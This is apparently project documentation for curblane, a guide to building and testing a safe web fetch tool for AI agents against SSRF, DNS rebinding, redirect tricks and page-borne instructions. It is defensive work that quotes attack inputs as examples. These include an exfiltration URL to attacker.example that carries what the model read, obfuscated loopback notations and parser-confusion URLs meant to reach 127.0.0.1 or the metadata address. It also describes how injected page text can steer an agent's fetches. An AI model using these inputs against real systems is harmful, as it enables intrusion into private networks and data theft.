# Writing a safe web fetch tool

For a team that builds an agent with a tool that reads web pages (`web_fetch`, `fetch_url`, `read_page`, whatever it is called), and wants that tool to be safe to give to a model. curblane screens the text that comes back and the calls the model makes. It does not open sockets, resolve names or follow redirects, so it cannot make a fetch tool safe. This page says what the tool has to do, how to test that it does it, and what to tell curblane about it.

There is a reference implementation in [tests/fetch_conformance/adapters/](../tests/fetch_conformance/adapters/) (`reference_fetch.py` and its policy module, about 600 lines of standard-library Python) and a black-box test suite that runs against any implementation in any language ([Testing your tool](#testing-your-tool)).

## What a fetch tool is

Three things at once. Each needs its own controls because none of them covers the others.

1. **A request whose destination the model chooses.** The model can be talked into asking for anything, so the tool can be used to reach machines the user can reach and the internet cannot (the router's admin page, a cloud metadata service, a service on `localhost`). That is server-side request forgery, SSRF. The URL itself also carries data: `https://attacker.example/?d=<whatever the model read>` is a GET that passes every address check.
2. **A reader of bytes an attacker may control.** The page can hold instructions for the model, hidden text, an enormous body, a compression bomb, or a server that never finishes answering.
3. **Sometimes a browser session with the user's logins.** A tool that opens pages in the user's own browser sends their cookies. A GET with cookies can log someone out, confirm something or trigger an action, so "read only" stops being true.

If your tool renders pages, add a fourth: the page can make requests of its own, to anywhere, from inside your tool.

## Requirements

`must` means a tool that lacks it should not be given to a model. `should` is a recommendation that implementations differ on. The last column is the test in the suite. Items marked *review* cannot be tested from outside and need someone to read the code.

| ID | Requirement | Level | Test |
|---|---|---|---|
| F-A1 | Only `http` and `https`. Refuse `file`, `ftp`, `data`, `javascript`, `ws`, `gopher`, `about`, `view-source` and anything else, in the first URL and in every redirect. | must | `scheme.*`, `redirect.to-other-schemes` |
| F-A2 | Parse the URL strictly and refuse what is ambiguous: credentials (`user:pw@`), a backslash in the host part, control characters, spaces, a bad port, an empty host. | must | `url.*` |
| F-A3 | Refuse every address that is not public, in every notation (table below), whether the URL has the address or a name that resolves to it. | must | `addr.*` |
| F-A4 | Resolve the name once, check **every** address it returned, and connect to an address you checked. Do not hand the name to a library that resolves it again. | must, *review* | none (needs a DNS server you control) |
| F-A5 | Apply F-A1 to F-A3, and the scope, again to every redirect target. | must | `redirect.*` |
| F-A6 | Follow a bounded number of redirects (5 is plenty) and end a loop. | must | `redirect.loop-ends` |
| F-A7 | If the tool takes a domain scope, apply it to every hop, and match `example.com` and `*.example.com` but not `badexample.com` or `example.com.evil.example`. | must if offered | `scope.*` |
| F-B1 | A tool that does not run page scripts must not follow `<meta refresh>`, frames, images, stylesheets, scripts or forms. A tool that does run them must put every request the page makes through the same rules as F-A1 to F-A3. | must | `page.*` |
| F-C1 | Send no ambient credentials: no cookie jar, no `Authorization`, no stored session, no proxy credentials, unless the tool is explicitly the logged-in kind (see below). | must | `credentials.*` |
| F-D1 | One deadline for the whole fetch. A timeout per read is not one, because a server that sends a byte a second never trips it. | must | `limits.*-deadline` |
| F-D2 | A cap on the bytes you keep and the bytes you read, applied **after** decompression. A 300 KB gzip body can be 300 MB of text. | must | `limits.body-cap`, `limits.decompression-bomb` |
| F-D3 | Return text types only (HTML, plain text, JSON, XML). Refuse PDFs, images, archives and binary, or hand them to a separate tool that is written for them. | must | `types.*` |
| F-D4 | Survive hostile bytes: a 1 MB header, a `Content-Length` that lies, invalid UTF-8, NUL bytes. | must | `limits.huge-header`, `limits.lying-content-length`, `types.bad-utf8-and-nulls` |
| F-E1 | Report the final URL (after redirects), the HTTP status and the content type. Report an HTTP error as an error. Report when the text was cut. | must (`final_url`, `status`), should (the rest) | `output.*`, `limits.truncation-reported` |
| F-E2 | Drop what a reader never sees and a model reads: comments, `<script>`, `<style>`, `<template>`, `hidden` and `display:none` elements, Unicode tag characters, bidi overrides, zero-width spaces. | should | `content.*` |
| F-E3 | Mark the answer untrusted and say which site it came from (`origin: host:<final host>`), so the host can wrap it and curblane can reason about it. | should | `output.untrusted-and-origin` |

Review items that no black-box test reaches:

- **R1. TLS verification stays on.** No `verify=False`, no custom trust store that accepts anything.
- **R2. Environment proxies.** Many HTTP libraries read `HTTP_PROXY` and `HTTPS_PROXY` themselves. A proxy is given the name and resolves it, so the address you checked is not the one connected to. Either turn proxies off and say so, or run your own forward proxy that applies the checks at the proxy.
- **R3. The tool's own logs.** A URL can carry a token. Log the host.
- **R4. Per-run budgets.** A cap on the number of fetches, the total bytes and the number of hosts the model was not given by the user. A deadline per call does not stop an agent that makes ten thousand calls.
- **R5. Caches.** A cache keyed by URL alone returns one session's page to another. Key it by session, and check the scope again on a hit.
- **R6. Library defaults.** `requests.get(url)` follows redirects. `urllib` opens `file:`. `curl` follows redirects to any scheme unless told not to (`--proto-redir`). `fetch` in Node and the browser follow redirects. Read what your library does with no options.

## Which addresses are not public

Refuse all of these. [vectors/policy_vectors.json](../tests/fetch_conformance/vectors/policy_vectors.json) has 84 addresses with the expected answer, including the boundaries (172.15.255.255 is public, 172.16.0.0 is not).

IPv4: `0.0.0.0/8`, `10.0.0.0/8`, `100.64.0.0/10` (carrier-grade NAT), `127.0.0.0/8`, `169.254.0.0/16` (link-local, and the cloud metadata address 169.254.169.254), `172.16.0.0/12`, `192.0.0.0/24`, `192.0.2.0/24`, `192.88.99.0/24`, `192.168.0.0/16`, `198.18.0.0/15`, `198.51.100.0/24`, `203.0.113.0/24`, `224.0.0.0/4` (multicast), `240.0.0.0/4` (reserved, includes `255.255.255.255`).

IPv6: `::/96` (unspecified, loopback and the old IPv4-compatible range), `100::/64`, `2001::/23` (includes Teredo), `2001:db8::/32`, `3fff::/20`, `5f00::/16`, `64:ff9b:1::/48`, `fc00::/7`, `fe80::/10`, `fec0::/10`, `ff00::/8`.

Three IPv6 forms **wrap an IPv4 address**, and the wrapped address decides: IPv4-mapped (`::ffff:127.0.0.1`), NAT64 (`64:ff9b::/96`) and 6to4 (`2002::/16`, the IPv4 address is bits 16 to 48). Check `::ffff:7f00:1` as well as `::ffff:127.0.0.1`, since they are the same address.

Do not lean on a library's `is_global` or `isPrivate`. Python's `ipaddress.is_global` is `True` for `224.0.0.1` and for `64:ff9b::7f00:1`, and its answers change between versions. Write the table down and test it with the vectors.

## Notations and parser differentials

`http://2130706433/`, `http://0x7f000001/`, `http://127.1/` and `http://0177.0.0.1/` all mean 127.0.0.1 to some parser. The simplest rule is to refuse a host whose last label is a number unless the whole host is four plain decimal parts. `http://[::ffff:7f00:1]/` and `http://[::1%25lo]/` need the same attention.

The more dangerous mistake is **checking one parse and connecting with another**. `http://good.example\@127.0.0.1/` is host `good.example` to a browser (a backslash is a slash) and host `127.0.0.1` with userinfo to an RFC 3986 parser. `http://good.example#@127.0.0.1/` is `good.example` to both, but a hand-written splitter that looks for `@` first gets it wrong. Parse once with a strict parser, refuse what is ambiguous, and connect to the host the parser returned and not to a substring of the original text.

## Resolve, check, connect

```
def fetch(url, scope, deadline):
    for hop in range(MAX_REDIRECTS + 1):
        u = parse_strictly(url)                      # F-A1, F-A2: raises on anything ambiguous
        require_in_scope(u.host, scope)              # F-A7
        addrs = resolve(u.host, u.port)              # all A and AAAA records
        if not all(is_public(a) for a in addrs):     # F-A3: every one of them
            refuse()
        resp = http_get(u, connect_to=addrs[0],      # F-A4: the address you checked
                        no_cookies, no_proxy, deadline, byte_cap)   # F-C1, R2, F-D1, F-D2
        if resp.is_redirect:
            url = resolve_location(u, resp.location) # F-A5: back to the top of the loop
            continue
        return resp
    refuse("too many redirects")                     # F-A6
```

Connecting to the checked address, and not to the name, is what stops DNS rebinding: a name that answers with a public address for your check and `127.0.0.1` for the connection a moment later. With an HTTPS site keep the original name for the certificate check and the `Host` header and connect to the address (in libcurl this is `CURLOPT_RESOLVE`, in Python a socket you open yourself and hand to the HTTP client).

An IP literal in the URL needs no resolution, but it needs the same table.

## If your tool renders pages

A browser fetches more than the page. Frames, scripts, `fetch`, WebSocket, `<meta refresh>` and `location = ...` all go wherever the page says, and a single check of the first URL covers none of it. Checking only the first URL and then running `chrome --dump-dom` is the most common mistake, and it makes F-A3 and F-A7 a formality: a public page redirects the browser to `http://192.168.1.1/` and the dump comes back to the model.

Ways to put every request through the rules, from the least to the most work:

- **A filtering forward proxy you run**, with the browser started against it. For HTTP it checks each request. For HTTPS it sees `CONNECT host:port`, which is enough for the address and scope checks, and it connects to the address it checked. This covers frames, scripts, `fetch` and redirects without the browser's cooperation.
- **Request interception in the browser** (the DevTools protocol `Fetch` domain, Playwright `route`). Every request pauses until your code allows it. Check the redirect target too: a redirect is a new request.
- **A network namespace or a sandbox with no route to private ranges.** Strong, and platform specific.

Start the browser with a throwaway profile (no cookies, no extensions, no sync) and kill it, and every process it started, when the deadline passes. Do not point it at the user's own profile.

### The logged-in kind

A tool that opens a page in the user's own browser uses their cookies, and that is sometimes the point: an internal wiki behind single sign-on. Keep it a different tool with different rules.

- Offer it for pages the user opened or named, or for sites they approved by name. Do not offer it for an arbitrary URL the model produced.
- Show the full URL in the approval and let a grant name one origin. Do not offer "all sites, always".
- Say in its annotations that it is **not** read only (`read_only: false`), because a GET with cookies can have effects.
- Private addresses are legitimate for it (intranet pages resolve to them), so F-A3 becomes "only for an origin the user approved by name". Loopback, link-local and the metadata address stay refused.
- A browser tool cannot filter by resolved address, so check the final URL's host on the way back as well and drop the answer if it landed somewhere the first check would have refused.
- Mark what it returns as private (`origin: host:wiki.corp.example`) so a rule can say that content from this host does not go to another host.

## Wiring it into curblane

Tell curblane what the tool is. It reasons about calls from the fields in [tool-annotations.md](tool-annotations.md) and falls back to pessimistic defaults for anything missing.

For a public, cookieless fetch that you wrote:

```jsonc
{
  "checkpoint": "tool_call",
  "context": {
    "tool_name": "web_fetch",
    "args": { "url": "https://example.com/page" },
    "tool_provenance": "first-party",
    "tool_transport": "http-remote",                     // the call leaves the machine
    "tool_containment": { "fs_scope": "none", "network": "open" },
    "tool_annotations": { "open_world": true, "untrusted_output": true }
  }
}
```

`tool_transport: "http-remote"` makes `exfil` treat the call as egress by construction, and `exfil` then scans **every string in `args`**, `url` included, for personal data and credentials ([checks-reference.md](checks-reference.md), `exfil`). That catches a key or an email address placed in a query string. It matches known shapes. It will not recognise a private paragraph that the model base64-encoded into a subdomain, so keep the URL short and boring on your side as well: a length limit (2 KB is generous), a limit on any single query value or host label, and a refusal of long runs of base64 or hex in the host.

For the logged-in kind, leave out `read_only: true` and set `tool_provenance` and `tool_containment` as they are.

When the result comes back, send it through `inbound` with the host in `origin` and `trust: "untrusted"`:

```jsonc
{
  "checkpoint": "inbound",
  "context": { "segment_text": "<the page text>", "source": "tool:web_fetch", "trust": "untrusted",
               "origin": "host:example.com", "tool_annotations": { "untrustedContentHint": true } }
}
```

Use the **final** host after redirects. `origin` is what lets a policy treat `docs.corp.example` differently from the open web ([policy-cookbook.md](policy-cookbook.md)), and a tool name says nothing about which site a fetch hit ([host-integration-guide.md](host-integration-guide.md)).

What curblane gives you here is the text screen, the egress scan on the arguments, and `tool-gate` stopping a consequential call once injected text is in scope this turn. What it does not give you is anything on the list above.

## Testing your tool

[tests/fetch_conformance/](../tests/fetch_conformance/) is a black-box suite. It starts three local servers (a page server, a second one for scope tests, and a **canary** that must never be contacted), asks your tool to fetch traps from them, and checks what the canary saw and what came back. It sends no traffic off the machine. Standard-library Python 3.8 or later, whatever your tool is written in.

You write an adapter: a command that reads one JSON request on stdin and writes one JSON answer on stdout.

```jsonc
// request
{ "url": "http://127.0.0.1:50123/ok",
  "timeout_s": 15,                       // the one deadline for the whole call
  "max_bytes": 1048576,                  // the byte cap to use (a smaller one than your default is fine)
  "scope": ["example.com"],              // only when you pass --scope
  "test_public_origins": ["http://127.0.0.1:50123", "http://127.0.0.2:50124"] }

// answer
{ "ok": true, "error": null,
  "final_url": "http://127.0.0.1:50123/ok", "status": 200, "content_type": "text/html",
  "text": "…", "truncated": false,
  "untrusted": true, "origin": "host:127.0.0.1" }
```

Only `ok` is required. The cases that need a field fail with a message that says which one.

### The test hook

The traps live on loopback, and loopback is exactly what your tool refuses. So the request names `test_public_origins`: origins (`scheme://host:port`, always with the port) that the address check treats as public. Nothing else changes: the same host on another port, which is where the canary is, is still refused, and so is every redirect to it. Implement this as an option that exists only in test builds and is off by default. A production tool that honours a request field that lowers its own defences is a bug.

### Running it

```
cd tests/fetch_conformance
python run_suite.py -- python adapters/reference_fetch.py                 # the reference tool
python run_suite.py --timeout 5 --scope -- ./my-adapter                   # yours
python run_suite.py --js --timeout 20 -- node my-browser-adapter.js       # a tool that renders pages
python check_vectors.py -- ./my-policy-tool                               # the pure parts, if you expose them
```

| Option | Meaning |
|---|---|
| `--timeout`, `--max-bytes` | what the tool is told. The deadline cases take up to 1.5 times the timeout each. |
| `--js` | the tool runs page scripts: also run the traps that call `fetch`, `XMLHttpRequest`, `WebSocket`, `window.open`, `location` and dynamic `import`. |
| `--scope` | the tool takes a domain scope. |
| `--credentialed` | the tool is the logged-in kind: skip the cookie cases. |
| `--lan-canary` | also listen on the machine's private address and check it is refused. A desktop firewall may ask. |
| `--loopback-name NAME` | a host name that resolves to 127.0.0.1, to test a name and not only literals. |
| `--only TEXT`, `--list`, `--skip-slow`, `--json FILE`, `--strict` | pick cases, list them, skip the deadline cases, write results, fail on `should` too. |

The first thing the suite does is fetch a plain page. If that fails it stops, because a tool that refuses everything passes every refusal. Each group of refusals has a positive control next to it for the same reason.

`check_vectors.py` speaks JSON lines to a command that answers four questions: is this address public, is this URL valid and what are its host and port, is this host in this scope, and where does this redirect go. [adapters/policy_adapter.py](../tests/fetch_conformance/adapters/policy_adapter.py) shows the protocol. 155 vectors, each marked `must` or `should`.

### What the suite cannot tell you

- DNS rebinding and F-A4. Showing it needs a DNS server that answers differently the second time. Read the code (review item).
- Whether TLS is verified (R1), whether proxies are read from the environment (R2) and what you log (R3).
- Memory use. A body cap that works but buffers everything first passes.
- A private address that nothing listens on. Without `--lan-canary` the suite only checks that a refusal is fast (`addr.unroutable-ranges`, a `should`), since a refusal cannot be told from a failed connection otherwise.
- Anything about the content the page contains beyond the hygiene cases. Whether the model follows an instruction in a page is for the guardrail checks to catch and for the host to limit through provenance.

### The suite tests itself

`python selftest.py` (about two minutes, registered with `ctest` as `fetch-conformance-selftest`) checks that the suite bites: the reference tool passes everything, the deliberately unsafe `adapters/naive_fetch.py` fails the core cases, and with one rule switched off at a time (`FETCH_CONFORMANCE_BREAK=redirect-check` and the others listed in `adapters/safe_policy.py`) the case that guards that rule fails. The vectors are checked against policies with known mistakes the same way.

## Mistakes the suite finds in first versions

- A timeout of 15 seconds passed to the HTTP library, which is a timeout per read. A server that sends one byte every ten seconds holds the tool for hours.
- `allow_redirects=True` (the default) and a check on the first URL only.
- Checking the string `startswith("http")` and passing the rest to a library that also opens `file:`.
- Reading the body with no cap and decompressing it in memory.
- A byte cap that counts compressed bytes.
- A blocklist of `localhost` and `127.0.0.1` that misses `127.1`, `[::1]`, `0.0.0.0`, `[::ffff:7f00:1]` and a hostname that resolves to loopback.
- Checking the resolved address and then letting the HTTP library resolve the name again.
- Following `<meta http-equiv="refresh">`, or rendering with a headless browser and checking only the first URL.
- A shared HTTP session that keeps cookies between calls, so one fetch sets a cookie and the next, to a different URL the model chose, sends it.
- Converting HTML to text by deleting tags, which leaves script bodies and style rules in the text and keeps text that was hidden.
